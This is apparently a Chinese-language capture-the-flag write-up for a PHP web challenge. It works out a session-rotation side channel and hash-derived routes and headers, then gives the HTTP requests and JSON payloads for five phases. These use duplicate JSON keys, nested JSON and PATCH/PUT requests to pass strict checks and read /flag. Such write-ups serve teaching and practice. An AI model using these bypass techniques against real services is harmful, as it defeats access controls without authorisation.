解题思路
1. 先定位状态机与“成功侧信道”
从 index.php 和 engine.php 可以看出：

初始会话状态：tier=0、next_route='sync'、next_mode='07'。
访问首页后：warm=true。
/?r=sync 固定进入 phase_a.php。
后续请求必须满足：
r === $_SESSION['next_route']
X-Case-Mode === $_SESSION['next_mode']
然后根据 tier 进入 phase_b～phase_e。
失败时调用 ctx_reset() 销毁会话，并返回 Verify Failed。
成功时调用 page_silent()，同样返回 Verify Failed，但不会销毁会话。
隐藏阶段在成功后还会轮换 PHPSESSID，因此可以直接把 响应是否下发新的 PHPSESSID 当作成功判据：

成功：响应带 Set-Cookie: PHPSESSID=<new>，会话数据保留。
失败：无新 Cookie，会话被销毁。
runtime/decoy.php 里的 archive、note、export、profile、ticket 都是诱饵，不会推进状态。

2. 动态路由和请求头公式
engine.php 提供了两个核心函数：


road(sid, n)  = sha256(sid + "::road" + n)[:16]
token(sid, n) = sha256(sid + "::mode" + n)[:16]
另外实际校验中还用到了两个派生函数：


anchor(c) = sha256(c + "::fold")
seal(a)   = sha256(a + "::audit2")
设：

C0：访问首页后拿到的初始 PHPSESSID
C1：Phase A 成功后的 PHPSESSID
C2：Phase B 成功后的 PHPSESSID
C3：Phase C 成功后的 PHPSESSID
C4：Phase D 成功后的 PHPSESSID
关键点是：

动态路由和请求头都使用当前轮换后的新 PHPSESSID。
但后续阶段的签名基准锚点固定为 anchor(C1)，即 Phase A 成功后保存下来的锚点，而不是当前 C2/C3/C4。
3. 各阶段 Payload
Phase A：首页预热 + 重复键 + 字段顺序
先访问：


GET /?r=home
然后：


POST /?r=sync
Content-Type: application/json
X-Case-Mode: 07
Body 必须保留重复的 marks 键：


{"case":"fold","marks":["x"],"marks":["y"],"bundle":"alpha"}
PHP 的 json_decode 对重复键采用最后一个值，同时保留第一次出现的键顺序，因此：

解析后的键顺序仍是 case → marks → bundle，可以通过严格字段顺序检查。
重复的 marks 键又能满足隐藏阶段对重复键的校验。
成功后会得到新的 PHPSESSID = C1。

Phase B：动态路由 + 动态请求头 + wrap 校验

POST /?r=<road(C1,2)>
X-Case-Mode: <token(C1,2)>
Body：


{"mark":"0e123","wrap":"<sha256(anchor(C1) + \"::\" + mark)>","shape":"6x3"}
即：


wrap = sha256(anchor(C1) + "::" + "0e123")
字段顺序必须是 mark、wrap、shape。

成功后得到 C2。

Phase C：PATCH + 嵌套 JSON 重复键
这里开始使用非标准 HTTP 方法 PATCH：


PATCH /?r=<road(C2,3)>
X-Case-Mode: <token(C2,3)>
Body 字段顺序为 case → pack → wrap → bundle：


{
  "case": "fold",
  "pack": "{\"marks\":[\"x\"],\"marks\":[\"y\"]}",
  "wrap": "<sha256(anchor(C1) + \"::\" + pack)>",
  "bundle": "alpha"
}
其中 pack 是一个嵌套 JSON 字符串，里面再次包含重复的 marks 键。

注意这里的 wrap 使用的是 anchor(C1)，不是 C2：


wrap = sha256(anchor(C1) + "::" + pack)
成功后得到 C3。

Phase D：PUT + left/right 两阶段窗口
使用 PUT：


PUT /?r=<road(C3,4)>
X-Case-Mode: <token(C3,4)>
先计算：


pulse = sha256(seal(anchor(C1)) + "::vault")
其中：


seal(anchor(C1)) = sha256(anchor(C1) + "::audit2")
需要连续发两次请求，窗口值为字符串 "2"：

第一次：


{"pulse":"<pulse>","kind":"left","window":"2"}
这次请求不会轮换会话，但会保留会话状态。

紧接着第二次：


{"pulse":"<pulse>","kind":"right","window":"2"}
这次完成后轮换会话，得到 C4。

整个 left → right 过程需要仓促完成，不能插入长时间等待。

Phase E：grant + window，最终读取 /flag

POST /?r=<road(C4,5)>
X-Case-Mode: <token(C4,5)>
计算：


grant = sha256(seal(anchor(C1)) + "::redeem")
Body：


{"grant":"<grant>","window":"8"}
注意 window 的值是字符串 "8"，不是数字 8。

阶段成功后会直接读取容器内的 /flag 并输出。